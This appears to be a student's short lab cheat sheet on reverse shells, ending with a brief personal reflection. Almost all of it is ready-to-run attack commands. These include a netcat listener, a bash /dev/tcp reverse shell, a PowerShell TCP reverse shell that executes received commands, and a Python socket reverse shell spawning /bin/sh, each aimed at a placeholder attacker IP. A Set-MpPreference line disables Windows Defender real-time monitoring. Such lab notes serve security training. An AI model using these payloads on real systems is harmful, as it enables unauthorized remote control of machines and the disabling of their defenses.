# Reverse Shells

**Opening a listening port (Attacker Side)**

nc -nlvp [port#]

**Access Port (Victim Side)**

/bin/bash -i >& /dev/tcp/[attacker IP]/[port#] 0>&1

**Setting Mp-Preference**

Set-MpPreference -DisableRealtimeMonitoring [$true/$false]

**WindowsScript**
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('[ATTACKER IP ADDRESS]',[PORT NUMBER]); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"

**Python Script**

python3 -c 'import socket,subprocess,os; s=socket.socket(); s.connect(("ATTACKER IP ADDRESS",PORT NUMBER)); os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2); subprocess.call(["/bin/sh"])'

Reflection:

This lab was actually pretty fun and interesting to see how to use these tools and how the scripts ran. I felt lost at times, but I worked through the issues effectively.